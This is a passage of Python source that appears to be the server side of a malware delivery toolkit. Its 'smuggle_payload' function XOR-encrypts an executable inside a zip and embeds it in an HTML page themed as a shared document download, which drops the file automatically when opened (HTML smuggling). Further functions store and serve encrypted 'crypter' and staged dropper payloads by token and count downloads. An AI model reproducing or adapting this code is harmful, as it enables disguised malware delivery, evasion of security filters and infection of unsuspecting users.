        "bg": "#f7f5f2",
        "zip_name": "Shared_Document.zip",
        "exe_name": "Shared_Document.exe",
    },
}


def smuggle_payload(binary_path: Path, theme: str = "sharepoint",
                    filename: str = "") -> dict:
    if not binary_path.exists():
        return {"status": "error", "error": "Binary not found"}

    raw = binary_path.read_bytes()
    if not raw:
        return {"status": "error", "error": "Binary is empty"}

    t = _SMUGGLE_THEMES.get(theme, _SMUGGLE_THEMES["sharepoint"])
    exe_name = filename if filename.endswith('.exe') else t["exe_name"]
    zip_name = t["zip_name"]

    zip_buf = io.BytesIO()
    with zipfile.ZipFile(zip_buf, 'w', zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(exe_name, raw)
    zip_bytes = zip_buf.getvalue()

    xor_key = secrets.token_bytes(16)
    encrypted = _xor_encrypt(zip_bytes, xor_key)

    CHUNK = 65536
    b64_chunks = []
    for off in range(0, len(encrypted), CHUNK):
        b64_chunks.append(base64.b64encode(encrypted[off:off + CHUNK]).decode("ascii"))

    js_array = ",\n".join(f'"{c}"' for c in b64_chunks)
    js_key = "[" + ",".join(str(b) for b in xor_key) + "]"

    html = f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>{t['title']}</title>
<style>
*{{margin:0;padding:0;box-sizing:border-box}}
body{{font-family:'Segoe UI',system-ui,-apple-system,sans-serif;background:{t['bg']};
color:#323130;display:flex;justify-content:center;align-items:center;min-height:100vh}}
.card{{background:#fff;border-radius:8px;box-shadow:0 2px 8px rgba(0,0,0,.12);
padding:48px 56px;text-align:center;max-width:480px;width:90%}}
.icon{{margin-bottom:24px}}
h1{{font-size:20px;font-weight:600;margin-bottom:8px;color:#201f1e}}
p{{font-size:14px;color:#605e5c;margin-bottom:24px;line-height:1.5}}
.bar{{width:100%;height:4px;background:#edebe9;border-radius:2px;overflow:hidden;margin-bottom:16px}}
.fill{{height:100%;width:0%;background:{t['accent']};border-radius:2px;transition:width .3s ease}}
.btn{{display:inline-block;padding:10px 24px;background:{t['accent']};color:#fff;
border:none;border-radius:4px;font-size:14px;font-weight:600;cursor:pointer;
text-decoration:none;transition:opacity .15s}}
.btn:hover{{opacity:.85}}
.note{{font-size:11px;color:#a19f9d;margin-top:20px}}
.hidden{{display:none}}
</style>
</head>
<body>
<div class="card">
<div class="icon">{t['icon_svg']}</div>
<h1>{t['heading']}</h1>
<p id="msg">{t['subtext']}</p>
<div class="bar"><div class="fill" id="bar"></div></div>
<a class="btn hidden" id="btn" href="#">Download manually</a>
<p class="note" id="note"></p>
</div>
<script>
(function(){{
var d=[
{js_array}
];
var k={js_key};
var bar=document.getElementById('bar');
var btn=document.getElementById('btn');
var msg=document.getElementById('msg');
var note=document.getElementById('note');
var fn="{zip_name}";
function b64d(s){{var r=atob(s),a=new Uint8Array(r.length);for(var i=0;i<r.length;i++)a[i]=r.charCodeAt(i);return a;}}
setTimeout(function(){{
var parts=[],total=0;
for(var c=0;c<d.length;c++){{parts.push(b64d(d[c]));total+=parts[c].length;bar.style.width=Math.round((c+1)/d.length*60)+'%';}}
var buf=new Uint8Array(total);var off=0;
for(var c=0;c<parts.length;c++){{buf.set(parts[c],off);off+=parts[c].length;}}
for(var i=0;i<buf.length;i++)buf[i]=buf[i]^k[i%k.length];
bar.style.width='100%';
var blob=new Blob([buf],{{type:'application/zip'}});var url=URL.createObjectURL(blob);
var a=document.createElement('a');a.href=url;a.download=fn;
document.body.appendChild(a);a.click();document.body.removeChild(a);
msg.textContent='Your download has started.';
note.textContent='If the file did not download, click the button below.';
btn.href=url;btn.download=fn;btn.classList.remove('hidden');
setTimeout(function(){{URL.revokeObjectURL(url);}},120000);
}},800);
}})();
</script>
</body>
</html>"""

    return {
        "status":       "ok",
        "smuggle_html": html,
        "theme":        theme,
        "zip_name":     zip_name,
        "exe_name":     exe_name,
        "payload_size": len(raw),
        "zip_size":     len(zip_bytes),
        "html_size":    len(html),
    }


# ---------------------------------------------------------------------------
# Staged PE crypter payload delivery (for /cpld/{token})
# ---------------------------------------------------------------------------

def register_crypter_payload(ciphertext: bytes, token: str | None = None) -> tuple[str, str]:
    """
    Store raw ChaCha20 ciphertext for staged PE crypter loader delivery.
    Pass the same token that was baked into the compiled binary so the URL matches.
    Returns (token, file_id).  Served at GET /cpld/{token}
    """
    if not token:
        token = secrets.token_urlsafe(16)
    file_id = f"c_{token}"
    dest = STAGED_DIR / file_id
    dest.write_bytes(ciphertext)
    staged_files[file_id] = dest
    return token, file_id


def _load_staged_files():
    for f in STAGED_DIR.iterdir():
        if f.is_file():
            staged_files[f.name] = f


_load_staged_files()


# ---------------------------------------------------------------------------
# GS2 stages (served at GET /st/{token})
# ---------------------------------------------------------------------------

stage_index: dict[str, dict] = {}


def register_stage(token: str, header: bytes, ciphertext: bytes, key: bytes = b"",
                   meta: dict | None = None) -> dict:
    """Store one GS2 stage under a token the dropper already has baked in.

    The header (nonce + Poly1305 tag) is stored beside the ciphertext, so the
    server needs no secret to serve a stage later or after a restart. When a
    key is given the seal is checked once here, so a broken stage fails at
    build time instead of on the target.
    """
    import hashlib

    from .stage_proto import open_sealed, parse_header

    parsed = parse_header(header)
    if parsed is None:
        raise ValueError("stage header is not a GS2 header")
    if len(ciphertext) != parsed["total"]:
        raise ValueError("stage length does not match the header")
    if key and open_sealed(header, key, ciphertext) is None:
        raise ValueError("stage tag does not verify")

    token = token.replace("/", "").replace("..", "")
    hdr_path = STAGED_DIR / f"h_{token}"
    ct_path = STAGED_DIR / f"c_{token}"
    hdr_path.write_bytes(header)
    ct_path.write_bytes(ciphertext)

    info = {
        "token": token,
        "file_id": f"h_{token}",
        "total": parsed["total"],
        "chunk": parsed["chunk"],
        "sha256": hashlib.sha256(ciphertext).hexdigest(),
        "created": int(ct_path.stat().st_mtime),
        "downloads": 0,
        "served_bytes": 0,
        "meta": meta or {},
    }
    stage_index[token] = info
    return info


def stage_get(token: str) -> dict | None:
    """Look up a stage, reloading the index from disk when needed."""
    token = (token or "").replace("/", "").replace("..", "")
    info = stage_index.get(token)
    if info:
        return info
    hdr_path = STAGED_DIR / f"h_{token}"
    ct_path = STAGED_DIR / f"c_{token}"
    if not hdr_path.exists() or not ct_path.exists():
        return None
    import hashlib

    from .stage_proto import parse_header

    parsed = parse_header(hdr_path.read_bytes())
    if parsed is None:
        return None
    ct = ct_path.read_bytes()
    info = {
        "token": token,
        "file_id": f"h_{token}",
        "total": parsed["total"],
        "chunk": parsed["chunk"],
        "sha256": hashlib.sha256(ct).hexdigest(),
        "created": int(ct_path.stat().st_mtime),
        "downloads": 0,
        "served_bytes": 0,
        "meta": {},
    }
    stage_index[token] = info
    return info


def stage_header(token: str) -> bytes | None:
    info = stage_get(token)
    if not info:
        return None
    path = STAGED_DIR / f"h_{token}"
    return path.read_bytes() if path.exists() else None


def stage_bytes(token: str, offset: int, length: int) -> bytes | None:
    info = stage_get(token)
    if not info:
        return None
    path = STAGED_DIR / f"c_{token}"
    if not path.exists():
        return None
    with path.open("rb") as fh:
        fh.seek(max(0, offset))
        data = fh.read(max(0, length))
    info["served_bytes"] += len(data)
    return data


def stage_note_hit(token: str) -> None:
    info = stage_get(token)
    if info and info.get("meta") is not None:
        if not info.get("last_hit"):
            info["downloads"] += 1
        import time
        info["last_hit"] = int(time.time())


def stage_stats() -> list[dict]:
    out = []
    for tok, info in sorted(stage_index.items(), key=lambda kv: kv[1]["created"], reverse=True):
        out.append({
            "token": tok,
            "total": info["total"],
            "chunk": info["chunk"],
            "sha256": info["sha256"],
            "created": info["created"],
            "downloads": info.get("downloads", 0),
            "served_bytes": info.get("served_bytes", 0),
            "last_hit": info.get("last_hit", 0),
            "meta": info.get("meta") or {},
        })
    return out


def stage_delete(token: str) -> bool:
    token = (token or "").replace("/", "").replace("..", "")
    removed = False
    for prefix in ("h_", "c_"):
        p = STAGED_DIR / f"{prefix}{token}"
        if p.exists():
            p.unlink()
            removed = True
    stage_index.pop(token, None)
    return removed
